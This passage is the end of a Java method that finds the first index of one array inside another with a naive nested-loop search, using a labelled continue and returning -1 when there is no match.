        outer:
        for (int i = 0; i + needle.length <= hay.length; i++) {
            for (int j = 0; j < needle.length; j++) if (hay[i + j] != needle[j]) continue outer;
            return i;
        }
        return -1;
    }
}
